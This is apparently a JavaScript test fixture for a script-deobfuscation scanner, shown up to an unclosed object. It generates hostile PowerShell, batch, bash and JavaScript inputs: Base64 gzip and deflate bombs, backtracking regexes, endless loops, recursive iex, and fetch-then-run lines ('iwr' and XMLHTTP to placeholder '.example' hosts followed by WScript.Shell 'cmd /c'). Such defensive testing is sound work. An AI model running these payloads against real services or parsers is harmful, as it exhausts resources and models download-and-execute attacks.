'use strict';
// hostile-scripts.js — PowerShell and cmd.exe written against the
// evaluators' bounds (src/decoders/ps-obfuscation.js, cmd-eval.js,
// script-eval.js): sizes, loops, recursion, layers, regular expressions,
// shared and self-referencing data, and text that is hard to read. Each
// must finish inside the per-file budget (PARSER_LIMITS.SCRIPT_EVAL_*)
// without holding much memory. Used by tests/unit/ps-eval.test.js (all in
// one process, loose assertions), the JavaScript ones by
// tests/unit/script-eval.test.js, and all by scripts/misc/hostile_scripts.js
// (each case in a process of its own, with its time and peak memory).
//
// Every script is inert: nothing here names a real host.

const zlib = require('node:zlib');

const b64 = (b) => Buffer.from(b).toString('base64');
// Deflate (raw) of `n` zero bytes, as Base64.
const deflateZeros = (n) => b64(zlib.deflateRawSync(Buffer.alloc(n)));
const gzipZeros = (n) => b64(zlib.gzipSync(Buffer.alloc(n)));

const PS = {
  // ── Sizes ──
  'a range of a billion': () => '$a = 1..1000000000; iex "x"',
  'a string times a billion': () => "$s = 'a' * 1000000000; iex $s",
  'an array times a billion': () => '$a = @(1) * 1000000000; iex "x"',
  '-join of ten million': () => '$s = -join (1..10000000); iex $s',
  '-split into 400 000': () => "$s = 'a,' * 400000; $p = $s -split ','; $q = $s -split ','; $r = $s.Split(','); iex $p[0]",
  "[string]::new('a', 1e9)": () => "$s = [string]::new([char]'a', 1000000000); iex $s",
  'New-Object byte[] 1e9': () => '$b = New-Object byte[] 1000000000; $c = [byte[]]::new(1000000000); iex "x"',
  'PadLeft of a billion': () => "$s = 'a'.PadLeft(1000000000); iex $s",
  '-f with a billion alignment': () => "$s = '{0,1000000000}' -f 'a'; iex $s",
  'Replace that grows': () => "$s = 'a' * 1000; for ($i = 0; $i -lt 100; $i++) { $s = $s.Replace('a', 'aa') }; iex $s",
  'a loop that doubles a string': () => "$s = 'ab'; while ($true) { $s += $s }; iex $s",
  'a loop that doubles an array': () => '$a = @(1, 2); while ($true) { $a = $a + $a }; iex "x"',
  // ── Time ──
  'an endless loop': () => 'while ($true) { $x = [char]65 }',
  'an endless for': () => 'for (;;) { $i++ }',
  'an endless do': () => 'do { $y = "a" + "b" } until ($false)',
  'a pipeline of a million': () => '$n = 0; 1..1000000 | % { $n += $_ }; iex "x"',
  'XOR over four megabytes': () => '$b = New-Object byte[] 4000000; for ($i = 0; $i -lt $b.Length; $i++) { $b[$i] = $b[$i] -bxor 5 }; iex "x"',
  'a million characters through a pipeline': () => "$s = 'a' * 1000000; $o = [char[]]$s | % { [char]([int]$_ -bxor 1) }; iex (-join $o)",
  '+= on a shared array': () => '$a = @(); for ($i = 0; $i -lt 200000; $i++) { $b = $a; $a += $i }; iex "x"',
  'a string built by += and read': () => "$s = 'a' * 500000; for ($i = 0; $i -lt 100000; $i++) { $s += 'b'; $null = $s[0]; $null = $s.IndexOf('z') }; iex 'x'",
  // ── Recursion and layers ──
  'unbounded recursion': () => "function f($x) { f ($x + 'a') }; f ''",
  'recursion through a script block': () => '$sb = { & $sb }; & $sb',
  'a script block in an array of itself': () => '$sb = { $a | % { & $_ } }; $a = @($sb, $sb); & $sb',
  'an Invoke-Expression that runs itself': () => "$s = 'iex $s'; iex $s",
  'Invoke-Expression fanning out': () => "$s = 'iex $s;' * 10; iex $s",
  'ScriptBlock.Create of itself': () => "$c = '& ([scriptblock]::Create($c))'; & ([scriptblock]::Create($c))",
  'ExpandString of itself': () => "$s = '$($ExecutionContext.InvokeCommand.ExpandString($s))'; $ExecutionContext.InvokeCommand.ExpandString($s)",
  'powershell -c of itself': () => "$env:x = 'powershell -c $env:x'; powershell -c $env:x",
  'a deflate bomb in Base64': () => "IEX (New-Object IO.StreamReader(New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('" + deflateZeros(200 * 1024 * 1024) + "'),[IO.Compression.CompressionMode]::Decompress))).ReadToEnd()",
  'a gzip bomb in Base64': () => "IEX (New-Object IO.StreamReader(New-Object IO.Compression.GzipStream([IO.MemoryStream][Convert]::FromBase64String('" + gzipZeros(200 * 1024 * 1024) + "'),[IO.Compression.CompressionMode]::Decompress))).ReadToEnd()",
  'a deflate bomb read in a loop': () => "$z = '" + deflateZeros(50 * 1024 * 1024) + "'; for ($i = 0; $i -lt 1000; $i++) { $d = New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String($z), [IO.Compression.CompressionMode]::Decompress); $m = New-Object IO.MemoryStream; $d.CopyTo($m); $a += ,$m.ToArray() }; iex 'x'",
  // ── Memory ──
  'megabyte hashtable keys': () => "$k = 'x' * 1000000; $h = @{}; for ($i = 0; $i -lt 100000; $i++) { $h[$k + $i] = 1 }; iex 'x'",
  'variables created by name in a loop': () => "$v = 'x' * 1000000; for ($i = 0; $i -lt 100000; $i++) { Set-Variable -Name ('v' + $i) -Value ($v + $i) }; iex 'x'",
  'one big array in many variables': () => '$a = 1..1000000; for ($i = 0; $i -lt 100000; $i++) { Set-Variable ("x" + $i) $a; New-Variable ("y" + $i) $a }; iex "x"',
  'an array inside itself': () => "$a = @(1, 2); $a[0] = $a; $s = [string]$a; $t = $a -join ','; $a | % { $_ } | Out-Null; $u = \"$a\"; iex 'x'",
  'arrays nested a hundred thousand deep': () => '$a = @(); for ($i = 0; $i -lt 100000; $i++) { $a = ,$a }; $s = "$a"; $t = $a.Foo; $u = [string]$a; $v = $a -eq 1; iex "x"',
  'fresh megabyte strings kept': () => "$s = 'a' * 1000000; $b = @(); for ($j = 0; $j -lt 100000; $j++) { $b += $s.ToUpper() }; iex 'x'",
  'a megabyte split into kept arrays': () => "$s = 'a' * 1000000; $b = @(); for ($j = 0; $j -lt 100000; $j++) { $b += ,($s -split '') }; iex 'x'",
  '[regex]::Matches of a million': () => "$m = [regex]::Matches('a' * 1000000, '.'); $n = [regex]::Matches('a' * 1000000, '.', 'RightToLeft'); iex 'x'",
  // ── Regular expressions ──
  'catastrophic -replace': () => "$s = 'a' * 40 + '!'; $t = $s -replace '(a+)+$', ''; $u = $s -split '(a|a)*b'; $v = $s -match '(a|aa)*b'; iex $t",
  '-replace a{0,300} three times on 200 KB': () => "$s = 'a' * 200000; $t = $s -replace 'a{0,300}a{0,300}a{0,300}b', 'x'; iex $t",
  '-match /a+b/ in a loop on 16 KB': () => "$s = 'a' * 16000; while ($true) { $null = $s -match 'a+b' }",
  '-split on an empty pattern of a megabyte': () => "$s = 'a' * 1000000; $p = $s -split ''; iex $p[1]",
  'switch -regex in a loop': () => "$s = 'a' * 10000; foreach ($i in 1..100000) { switch -regex ($s) { 'a+b' { $x = 1 } default { $y = 2 } } }; iex 'x'",
  '-like with a long pattern': () => "$s = 'a' * 100000; $r = $s -like ('*a' * 2000 + 'b'); $q = $s -like ('[a' * 100000); iex 'x'",
  'a replacement full of ${': () => "$s = 'a' * 1000; $t = $s -replace 'a', ('${' * 50000); iex $t",
  'Split on many strings': () => "$s = 'a' * 1000000; $seps = @(); for ($i = 0; $i -lt 100000; $i++) { $seps += 'ab' + $i }; $p = $s.Split([string[]]$seps, 'None'); iex 'x'",
  // ── Text that is hard to read ──
  'ten thousand nested parentheses': () => '$x = ' + '('.repeat(10000) + '1' + ')'.repeat(10000),
  'ten thousand nested subexpressions': () => '$x = ' + '$('.repeat(10000) + '1' + ')'.repeat(10000),
  'ten thousand nested script blocks': () => '$x = ' + '{'.repeat(10000) + '1' + '}'.repeat(10000) + '; & $x',
  'ten thousand nested strings': () => '$x = ' + '"$('.repeat(10000) + "'a'" + ')"'.repeat(10000),
  'a hundred thousand + of literals': () => '$x = ' + Array(100000).fill("'a'").join(' + ') + '; iex $x',
  'a megabyte of one keyword': () => 'iex '.repeat(250000),
  'a megabyte of backticks': () => '`'.repeat(1000000),
  'a megabyte of quotes': () => '"'.repeat(500000) + "'".repeat(500000),
  "a megabyte of +''+": () => "$x = 'a'" + "+''".repeat(330000),
  'a deep member chain': () => '$x = $a' + '.b'.repeat(200000),
  'a deep index chain': () => '$x = $a' + '[0]'.repeat(200000),
  'a megabyte of -join -split': () => "$x = 'a'" + ' -join -split'.repeat(80000),
  'a megabyte of statements': () => '$x=1;'.repeat(200000) + "iex 'x'",
  'a megabyte here-string': () => "$h = @'\n" + 'a'.repeat(1000000) + "\n'@\niex $h",
  'a megabyte of dollar braces': () => '${'.repeat(500000),
  'a megabyte of unclosed strings over lines': () => "x '\n".repeat(250000),
  'a megabyte number': () => '$x = ' + '1'.repeat(1000000),
  'a megabyte of typographic quotes and dashes': () => '\u2018\u2013\u201c'.repeat(330000),
  'a megabyte of format strings': () => "$x = '" + '{0}'.repeat(300000) + "' -f 'a'; iex $x",
  'a megabyte of [char] casts': () => '$x = ' + '[char]'.repeat(160000) + '65',
  // ── Paths that read a long string again and again ──
  'a megabyte command name in a loop': () => "$n = 'a' * 1000000; while ($true) { & $n; . $n }",
  'hashtable lookups by a megabyte key': () => "$k = 'K' * 1000000; $h = @{ a = 1 }; while ($true) { $x = $h[$k]; $y = $h.ContainsKey($k) }",
  '[regex]::Escape of a megabyte in a loop': () => "$s = '.' * 500000; while ($true) { $e = [regex]::Escape($s); $u = [regex]::Unescape($e) }",
  '[int] of a megabyte string in a loop': () => "$s = ' ' * 1000000; while ($true) { $x = $s -as [int]; $y = $s -lt 'b' }",
  'an unknown branch that starts cmd': () => "$u = Get-Random; foreach ($i in 1..2000) { if ($u) { cmd /c \"set a$i=1&& echo %a$i%\"; $env:x = $i } }",
  'streams over streams a hundred thousand deep': () => "$s = [IO.MemoryStream][Convert]::FromBase64String('" + b64(zlib.deflateRawSync(Buffer.from('x'))) + "'); for ($i = 0; $i -lt 100000; $i++) { $s = New-Object IO.Compression.DeflateStream($s, [IO.Compression.CompressionMode]::Decompress) }; iex (New-Object IO.StreamReader($s)).ReadToEnd()",
  // ── Large strings built and dropped (see `churn` in script-eval.js) ──
  'two-byte megabyte strings upper-cased in a loop': () => "$s = ([string][char]0x4e00) * 1000000; while ($true) { $t = $s + 'x'; $u = $t.ToUpper() }",
  'a [char[]] of a megabyte joined in a loop': () => "$s = ([string][char]0x4e00) * 1000000; while ($true) { $a = [char[]]$s; $t = $a -join ','; $u = \"$a\" }",
  'a million numbers joined in a loop': () => '$a = 1..1000000; while ($true) { $t = $a -join ","; $u = [string]$a; $v = "$a" }',
  'GetString of four megabytes in a loop': () => '$b = New-Object byte[] 4000000; while ($true) { $t = [Text.Encoding]::Unicode.GetString($b); $u = [Text.Encoding]::UTF8.GetString($b) }',
  'many functions defined in unknown branches': () => "$u = Get-Random; foreach ($i in 1..100000) { if ($u) { function f$i { 'x' } }; f1 }",
  // ── What an operation makes while it runs, kept by the script ──
  // (a result built a piece at a time is a chain of a million pieces
  // until it is read: ScriptEval.TextBuf)
  '-replace of a megabyte, results kept': () => "$s = 'a' * 1000000; iex 'x'; $k = @(); while ($true) { $t = $s -replace 'a', 'b'; $k += ,$t }",
  '[regex]::Replace of a megabyte, results kept': () => "$s = 'a' * 1000000; iex 'x'; $k = @(); while ($true) { $k += ,[regex]::Replace($s, 'a', 'b') }",
  '-f of a megabyte format string, kept': () => "$f = 'a' * 1000000; $k = @(); while ($true) { $k += ,($f -f 1) }; iex 'x'",
  'ToBase64String of four megabytes, kept': () => "$b = New-Object byte[] 700000; $k = @(); while ($true) { $k += ,[Convert]::ToBase64String($b) }; iex 'x'",
  "ToUpper of a megabyte of 'ß', kept": () => "$s = ([string][char]0xDF) * 1000000; $k = @(); while ($true) { $k += ,$s.ToUpper() }; iex 'x'",
  'a [char[]] of a megabyte through a pipeline, kept': () => "$s = 'a' * 1000000; iex 'x'; $k = @(); $h = @{}; $i = 0; while ($true) { $t = $s.ToCharArray() | % { $_ }; $k += ,$t; $h[$i++] = $t }",
  'a gzip bomb read to the end in a loop, kept': () => "$z = '" + b64(zlib.gzipSync(Buffer.alloc(6 * 1024 * 1024, 97))) + "'; $k = @(); while ($true) { $k += (New-Object IO.StreamReader(New-Object IO.Compression.GzipStream([IO.MemoryStream][Convert]::FromBase64String($z), [IO.Compression.CompressionMode]::Decompress))).ReadToEnd() }",
  'a deflate of UTF-8 text read to the end in a loop, kept': () => "$z = '" + b64(zlib.deflateRawSync(Buffer.from('\u4e00'.repeat(2 * 1024 * 1024), 'utf8'))) + "'; $k = @(); while ($true) { $k += (New-Object IO.StreamReader(New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String($z), [IO.Compression.CompressionMode]::Decompress))).ReadToEnd() }",
  'a SecureString of 800 KB in a loop': () => "$k = [byte[]](1..32); $s = '76492d1116743f0423413b16050a5345' + ('MgB8AEgA' * 100000); $keep = @(); while ($true) { $p = ConvertTo-SecureString $s -Key $k; $keep += $p }",
  // ── Text that is hard to read (the tree it makes) ──
  'a pipeline of ninety thousand stages': () => "iex 'x'; $a = 1" + ' | % { $_ }'.repeat(90000) + '; iex "x"',
  'an array literal of 200 000 strings': () => "iex 'x'; $a = " + '"x",'.repeat(200000) + '"y"',
  'unclosed here-strings on every line': () => "iex 'x'\n" + "@'\nx\n".repeat(150000),
  'unclosed strings on every line': () => "iex 'x'\n" + "x 'a\n".repeat(150000),
  'unclosed here-strings after code on every line': () => "iex 'x'\n" + "$a = @'\n".repeat(110000),
  // ── From the review's families ──
  'a megabyte joined with a megabyte separator': () => "$sep = 'x' * 1000000; $t = (1..100000) -join $sep; iex $t",
  'format repeats a megabyte': () => "$t = ('{0}' * 100000) -f ('x' * 1000000); iex $t",
  'a hashtable literal of 100 000 entries': () => '$h = @{' + Array.from({ length: 100000 }, (_, i) => 'k' + i + '=1').join(';') + '}; while ($true) { $s = "$h"; $k = $h.Keys; $h2 = $h + $h; $h.Clone() }',
  'many resolved urls': () => Array.from({ length: 12000 }, (_, i) => "$u" + i + " = 'ht' + 'tp://h" + i + ".example' + '.invalid/p" + i + "'; iwr $u" + i).join('\n') + "\niex 'x'",
};

// PowerShell loops cut short: every write to a scope seen, what the
// scopes reach made unknown.
Object.assign(PS, {
  'a cut loop over a hundred thousand objects': () => "$l = @(); for ($j = 0; $j -lt 100000; $j++) { $l += @{ n = $j } }; for (;;) { $x++ }",
  'a cut loop writing ten thousand variables by iex': () => "for ($i = 0; ; $i++) { iex ('$v' + ($i % 10000) + ' = 1') }",
  'branches past four deep that call': () => 'function g { $script:x++ }; $x = 0; ' + 'if ($env:NOPE_A) { g; '.repeat(40) + '}'.repeat(40),
  'a loop on unknowns passing a value down a chain': () => '$a0 = 0; while ($env:NOPE_B) { ' + Array.from({ length: 300 }, (_, i) => '$a' + (i + 1) + ' = $a' + i + ';').join(' ') + ' $a0 = $env:NOPE_C }',
  // Arms that put objects back, catches on errors PowerShell raises,
  // functions arms define.
  'an arm changing a hashtable of a hundred thousand keys, often': () => "$h = @{}; for ($i = 0; $i -lt 100000; $i++) { $h['k' + $i] = $i }; for ($j = 0; $j -lt 3000; $j++) { if ((Get-Random) -gt 5) { $h.k1 = $j } }; iex 'x'",
  'an arm filling an ArrayList, in a loop on unknowns': () => "$l = New-Object System.Collections.ArrayList; for ($i = 0; $i -lt 50000; $i++) { [void]$l.Add($i) }; while ((Get-Random) -gt 5) { if ((Get-Random) -gt 3) { [void]$l.Add('x') } else { $l.RemoveAt(0) } }; iex 'x'",
  'catch arms nested sixty deep': () => { let b = "$s += 'x'"; for (let l = 0; l < 60; l++) b = 'try { ' + b + "; $null = 'abc'.Substring(" + (l % 5) + ") } catch { $s += 'c' }"; return "$s = 'a'; " + b + '; iex $s'; },
  'a try block in a function called a hundred thousand times': () => "$h = @{ k = 1 }; function f { try { $h.k = $h.k + 1; $x = [int]'q' } catch { $h.j = 1 } }; for ($i = 0; $i -lt 100000; $i++) { f }; iex 'x'",
  'a function defined in arms, called in a loop': () => "for ($i = 0; $i -lt 30000; $i++) { if ((Get-Random) -gt 5) { function g { 'a' } } else { function g { 'b' } }; $x = g }; iex 'x'",
  'functions redefined in nested arms a hundred deep': () => "function g { 'z' }; " + "if ((Get-Random) -gt 5) { function g { 'a' }; ".repeat(100) + '}'.repeat(100) + "; for ($i = 0; $i -lt 10000; $i++) { $x = g }; iex 'x'",
  '.Invoke() of a block that may throw, a hundred thousand times': () => "$h = @{ k = 1 }; $sb = { $h.k = 2; $y = [int]$args[0]; $h.j = 3 }; for ($i = 0; $i -lt 100000; $i++) { $null = $sb.Invoke('q') }; iex 'x'",
  'an object journal growing in one arm': () => "$a = @(); for ($i = 0; $i -lt 20000; $i++) { $a += ,(New-Object System.Collections.ArrayList) }; if ((Get-Random) -gt 5) { foreach ($x in $a) { [void]$x.Add(1) } }; iex 'x'",
});

const CMD = {
  'a variable doubled in a goto loop': () => '@echo off\nset a=xy\n:l\nset a=%a%%a%\ngoto l\n',
  'for /l of a billion': () => '@echo off\nfor /l %%i in (1,1,1000000000) do set x=%%i\n',
  'a goto loop': () => ':a\ngoto a\n',
  'call of itself': () => '@echo off\n:x\ncall :x\ncall %0\n',
  'a megabyte of percent signs': () => '%'.repeat(1000000),
  'a megabyte of carets': () => '^'.repeat(1000000),
  'a megabyte of quotes (cmd)': () => '"'.repeat(1000000),
  'a megabyte of delayed expansions': () => 'setlocal enabledelayedexpansion\necho ' + '!a:'.repeat(250000),
  'a megabyte of percent colons': () => 'echo ' + '%a:~'.repeat(250000),
  'a hundred thousand nested parentheses': () => '('.repeat(100000) + 'echo x' + ')'.repeat(100000),
  'cmd /c nested a thousand deep': () => 'cmd /c "'.repeat(1000) + 'echo x',
  'echo into cmd that echoes itself': () => '@echo off\nset c=echo %%c%% ^| cmd\ncall echo %c% | cmd\n',
  'a megabyte variable cut in a loop': () => '@echo off\nsetlocal enabledelayedexpansion\nset a=' + 'x'.repeat(1000000) + '\nfor /l %%i in (1,1,1000000) do set b=!a:~%%i,1!\n',
  'for /f over a megabyte of output': () => "@echo off\nset a=" + 'x '.repeat(400000) + "\nfor /f \"tokens=*\" %%a in ('echo %a%') do echo %%a\n",
  'a megabyte of if': () => 'if ' + '1 '.repeat(330000) + '(echo x)',
  'a megabyte of echo with parentheses': () => '(echo ' + ')'.repeat(1000000),
  'a megabyte of set': () => '@echo off\n' + 'set a=b\n'.repeat(120000),
  'many variables a megabyte each': () => '@echo off\nset v=' + 'x'.repeat(1000000) + '\nfor /l %%i in (1,1,10000) do set v%%i=%v%\n',
  'pipes a thousand long': () => 'echo x' + ' | cmd'.repeat(1000),
  'a megabyte of COMSPEC substrings': () => 'echo ' + '%COMSPEC:~0,1%'.repeat(70000),
  'powershell started a thousand times': () => '@echo off\nfor /l %%i in (1,1,100000) do powershell -enc ' + Buffer.from("iex 'iex ''x'''", 'utf16le').toString('base64') + '\n',
  'a launcher whose PowerShell loops': () => 'cmd /c powershell -c "while ($true) { $x = 1 }"',
  'for /f with a megabyte of delims': () => '@echo off\nfor /f "delims=' + ' '.repeat(1000000) + 'tokens=1" %%a in ("x") do echo %%a\n',
  'set /a of a megabyte in a loop': () => '@echo off\nset e=' + '1+'.repeat(500000) + '1\nfor /l %%i in (1,1,1000000) do set /a x=%e%\n',
  'call of a megabyte line in a loop': () => '@echo off\nset e=' + 'x'.repeat(1000000) + '\nfor /l %%i in (1,1,1000000) do call echo %%e%%\n',
  'pipes in a loop with many variables': () => '@echo off\nfor /l %%i in (1,1,4000) do set v%%i=x\nfor /l %%i in (1,1,100000) do echo x | cmd\n',
  // ── One enormous logical line (a caret at every line's end) ──
  'a set continued over 300 000 lines': () => '@echo off\nset a=1' + '^\n2'.repeat(300000) + '\necho %a%\necho %comspec:~0,1%\n',
  'an echo continued over 100 000 lines': () => '@echo off\n' + 'echo x ^\n'.repeat(100000) + 'echo %comspec:~0,1%\n',
  'one line of 4 000 commands, many times': () => '@echo off\n' + ('echo x&'.repeat(4000) + 'echo y\n').repeat(25),
  // ── setlocal copies the variables ──
  'setlocal in a loop with 4 000 variables': () => '@echo off\nfor /l %%i in (1,1,4000) do set v%%i=x\nfor /l %%i in (1,1,1000000) do setlocal\n',
  // ── From the review's families ──
  'substitution with a megabyte search': () => '@echo off\nsetlocal enabledelayedexpansion\nset a=' + 'x'.repeat(1000000) + '\n:l\nset b=!a:' + 'x'.repeat(4000) + 'y=z!\nset c=!a:*y=!\nset d=%a:x=%\ngoto l\n',
  'call prefixes a megabyte long': () => '@echo off\nset a=1\n' + 'call '.repeat(200000) + 'echo %%a%%\n',
  'percent halving chain': () => '@echo off\nset a=b\ncall call call call call call call call call call echo ' + '%'.repeat(900000) + 'a\n',
  'for /f tokens over a megabyte': () => '@echo off\nset a=' + 'x '.repeat(400000) + '\n:l\nfor /f "tokens=1-31* delims= " %%a in ("%a%") do set b=%%a%%b%%c%%z\nfor /f "tokens=1,2,3*" %%a in ("%a%") do set c=%%d\ngoto l\n',
  'cmd /v /c with a megabyte and delayed expansion': () => '@echo off\nset a=' + 'x'.repeat(1000000) + '\n:l\ncmd /v:on /c "set b=!a!!a!& echo !b!"\ncmd /c "%a%"\necho %a% | cmd /v /q\ngoto l\n',
  'a chain of delayed sets that doubles': () => '@echo off\nsetlocal enabledelayedexpansion\nset a0=x\n' + Array.from({ length: 35000 }, (_, i) => 'set a' + (i + 1) + '=!a' + i + '!!a' + i + '!').join('\n') + '\n',
};

// Whole-scan cases for the pattern decoders that read the same files as
// the evaluators (cmd-obfuscation.js, ps-mini-evaluator.js,
// bash-obfuscation.js, the Base64 / zlib path): a variable of a megabyte
// expanded many times in one candidate, times the candidate cap; what the
// findings keep (PARSER_LIMITS.DEOBF_*, ENCODED_INFLATE_TOTAL). `tag` is
// the format tag the scan is given.
const X = 'x'.repeat(1000000);
let bombB64 = null;
const bomb16 = () => bombB64 || (bombB64 = b64(zlib.gzipSync(Buffer.concat([Buffer.from('iwr http://x.example.invalid/a '), Buffer.alloc(16 * 1024 * 1024 - 64, 97)]))));
const manyScripts = (n, body, passes) => Array.from({ length: n }, (_, i) => 'var s' + i + ' = "' + b64(Buffer.from(
  'var x = new ActiveXObject("MSXML2.XMLHTTP"); x.open("GET", "http://h' + i + '.example/", false); x.send(); var t = x.responseText; var big = new Array(1 << 18).join("a");\n'
  + 'for (var k = 0; k < ' + (passes || 400) + '; k++) t.split("").map(function (c) { ' + body + ' });\nnew ActiveXObject("WScript.Shell").Run("cmd /c echo " + t);')) + '";').join('\n');
const SCAN = {
  'a megabyte variable, 300 references a line, 60 lines': { tag: 'bat', src: () => '@echo off\nset a=' + X + '\n' + ('echo ' + '%a%'.repeat(300) + '\n').repeat(60) },
  'a megabyte variable, three references a line, 1 000 lines': { tag: 'bat', src: () => '@echo off\nset a=' + X + '\n' + 'echo %a%%a%%a%\n'.repeat(1000) + 'echo %comspec:~0,1%\n' },
  'a megabyte variable through !%a%! 200 times a line': { tag: 'bat', src: () => '@echo off\nsetlocal enabledelayedexpansion\nset a=' + X + '\n' + ('echo ' + '!%a%!'.repeat(200) + '\n').repeat(60) },
  'a megabyte variable in for /f commands': { tag: 'bat', src: () => '@echo off\nset a=' + X + '\n' + ("for /f %%i in ('" + '%a%'.repeat(130) + "') do call %%i\n").repeat(60) },
  'megabyte slices of a variable, 60 a line': { tag: 'bat', src: () => '@echo off\nset a=' + X + '\n' + ('echo ' + '%a:~0,1000000%'.repeat(60) + '\n').repeat(60) },
  ".replace() chain that multiplies": { tag: 'ps1', src: () => "$x = '" + 'x'.repeat(80) + "'.replace('x','" + 'y'.repeat(400000) + "').replace('y','" + 'z'.repeat(400000) + "')" },
  '-f repeating a long literal, 50 times': { tag: 'ps1', src: () => Array.from({ length: 50 }, () => "$x = '" + '{0}'.repeat(20) + "' -f '" + 'iex '.repeat(5000) + "'").join('\n') },
  'variables doubled by + three times': { tag: 'ps1', src: () => "$a = '" + 'x'.repeat(390) + "'\n$b = " + Array(130).fill('$a').join('+') + '\n$c = ' + Array(130).fill('$b').join('+') + '\n$d = ' + Array(130).fill('$c').join('+') + '\n&($d)\niex $d' },
  '-join with a long separator': { tag: 'ps1', src: () => "$a = '" + 'x'.repeat(390) + "'\n$b = " + Array(130).fill('$a').join('+') + "\n$c = 1..1000 -join $b\n$d = $c + $c\n&($d)" },
  '-split with a pattern that backtracks': { tag: 'ps1', src: () => "$a = '" + 'a'.repeat(390) + "'\n$b = $a + $a + $a\n$c = $b -split '(a|aa)+b'\n$d = $a -split '(a+)+b'\niex $c" },
  'Get-Command with sixty stars': { tag: 'ps1', src: () => '&(gcm i' + '*'.repeat(62) + 'q) x' },
  'bash slices of a long value, 500 a line': { tag: 'bash', src: () => "a='" + 'curl '.repeat(60) + "'\n" + Array.from({ length: 60 }, () => 'echo ' + '${a:0:300}'.repeat(500)).join('\n') },
  'forty-five gzip bombs in Base64': { tag: 'ps1', src: () => Array.from({ length: 45 }, (_, i) => '$z' + i + " = '" + bomb16() + "'").join('\n') },
  // Many scripts in one file, each decoded from Base64 and evaluated in
  // turn, each with a second evaluation (the host model's) that spends
  // whatever it is given: callbacks asked what they give, each to the
  // end of its steps; the same with a callback that is slow. The
  // allowance of the second evaluations is the file's, not a script's
  // (ScriptEval `startModel`).
  'sixteen scripts in Base64, each second evaluation spending its steps': { tag: 'js', src: () => manyScripts(16, 'var n = 0; while (n < 100000) n++; return c.charCodeAt(0);') },
  'sixteen scripts in Base64, each second evaluation spending its time': { tag: 'js', src: () => manyScripts(16, 'return (big + "b").replace(/a/g, "c").length + /(a|aa)+$/.test(big.slice(0, 30) + "b");', 2000) },
};

// JavaScript the evaluator now reads whatever the file is tagged (the
// gate is the parser's), with loops cut short and the rest of a list run
// as an arm: text that is hard to read, loops that never end, writes too
// many to follow. Each with the tag it is scanned under.
const JS = {
  // ── Text read as JavaScript to decide whether it is ──
  'a megabyte of open parentheses': { tag: 'plaintext', src: () => 'eval("1");\n' + '('.repeat(1000000) },
  'a list of 400 000 lines that never closes': { tag: 'bash', src: () => 'var a = [\n' + "'x',\n".repeat(400000) },
  'a statement that fails on every one of 300 000 lines': { tag: 'plaintext', src: () => 'eval("1")\n' + 'a b\n'.repeat(300000) },
  'a megabyte of slashes': { tag: 'plaintext', src: () => 'eval("1");\n' + 'a/'.repeat(500000) },
  'regular expressions that look like comments': { tag: 'js', src: () => 'eval("1"); ' + 'x = /\\/\\/*/g; '.repeat(150000) },
  'template literals nested 300 000 deep': { tag: 'plaintext', src: () => 'eval("1");\n' + '`${'.repeat(300000) },
  'template literals nested 300 deep, each long': { tag: 'js', src: () => 'eval("1"); var t = ' + '`${'.repeat(300) + 'x'.repeat(10000) + '}`'.repeat(300) },
  'a payload of four megabytes in a literal': { tag: 'plaintext', src: () => 'var s = "' + 'A'.repeat(4000000) + '"; eval(s.slice(0, 10));' },
  'a megabyte of comments around a loop': { tag: 'plaintext', src: () => '/*' + ' '.repeat(1000000) + '*/ eval("1"); for (;;) { x = "a" + "b"; }' },
  'PowerShell that reads as JavaScript': { tag: 'ps1', src: () => "$a = 'po' + 'wer' + 'shell'; " + "$b = $a + 'x';\n".repeat(100000) },
  // ── Loops ──
  'a loop writing to five thousand arrays': { tag: 'js', src: () => 'var a = []; for (var i = 0; i < 5000; i++) a.push([]); eval("1"); for (;;) { for (var j = 0; j < 5000; j++) a[j].push(1); }' },
  'a loop writing five thousand variables by eval': { tag: 'js', src: () => 'eval("1"); for (var i = 0; ; i++) { eval("v" + (i % 6000) + " = i"); }' },
  'a cut loop in every one of 200 functions': { tag: 'js', src: () => Array.from({ length: 200 }, (_, i) => 'function f' + i + '() { var s = ""; for (;;) { s += "a"; } }').join('\n') + '\n' + Array.from({ length: 200 }, (_, i) => 'f' + i + '();').join('') },
  'loops nested twenty deep, each endless': { tag: 'js', src: () => 'eval("1"); ' + 'for (;;) { '.repeat(20) + 'x = 1;' + ' }'.repeat(20) },
  'two thousand unknown continues in a loop': { tag: 'js', src: () => 'var n = 0; eval("1"); for (var i = 0; i < 1000000; i++) {\n' + 'if (Math.random() < 0.5) continue; n = n + 1;\n'.repeat(2000) + '}' },
  'unknown breaks in a switch in a loop': { tag: 'js', src: () => 'eval("1"); for (var i = 0; ; i++) { switch (Math.random()) {' + ' case 1: x = "a"; break;'.repeat(3000) + ' } }' },
  'a fixed loop that returns on every unknown': { tag: 'js', src: () => 'function f() { for (;;) {' + ' if (Math.random()) return 1;'.repeat(3000) + ' } } eval("1"); for (var i = 0; i < 100000; i++) f();' },
  // Arms that copy what they change, passes that settle, catches on what
  // a try block may have left, returns followed to the end of a call.
  'a big array changed in an arm on every pass': { tag: 'js', src: () => 'var a = []; for (var j = 0; j < 500000; j++) a.push(j); eval("1"); for (var i = 0; i < 1000000; i++) { if (Math.random()) a[i % 7] = i; }' },
  'ten thousand objects changed in one arm': { tag: 'js', src: () => 'var o = []; for (var j = 0; j < 10000; j++) o.push({ k: j }); eval("1"); if (Math.random()) { for (var j = 0; j < 10000; j++) o[j].k = 0; }' },
  'branches nested two hundred deep, each calling': { tag: 'js', src: () => 'function g() { x = x + 1; } var x = 0; eval("1"); ' + 'if (Math.random()) { g(); '.repeat(200) + '}'.repeat(200) },
  'a deep arm over a large object graph': { tag: 'js', src: () => 'var r = {}; var c = r; for (var j = 0; j < 150000; j++) { c.n = { v: j }; c = c.n; } function g() { r.v = 1; } eval("1"); ' + 'if (Math.random()) { '.repeat(20) + 'g();' + '}'.repeat(20) },
  'a loop on unknowns passing a value down a chain': { tag: 'js', src: () => 'var ' + Array.from({ length: 400 }, (_, i) => 'a' + i + ' = 0').join(', ') + '; eval("1"); while (Math.random()) { ' + Array.from({ length: 399 }, (_, i) => 'a' + (i + 1) + ' = a' + i + ';').join(' ') + ' a0 = Math.random(); }' },
  'a try block that writes a thousand variables, then may throw': { tag: 'js', src: () => 'eval("1"); for (var k = 0; k < 2000; k++) { try { ' + Array.from({ length: 1000 }, (_, i) => 'v' + i + ' = k;').join(' ') + ' Math.foo(); } catch (e) { } }' },
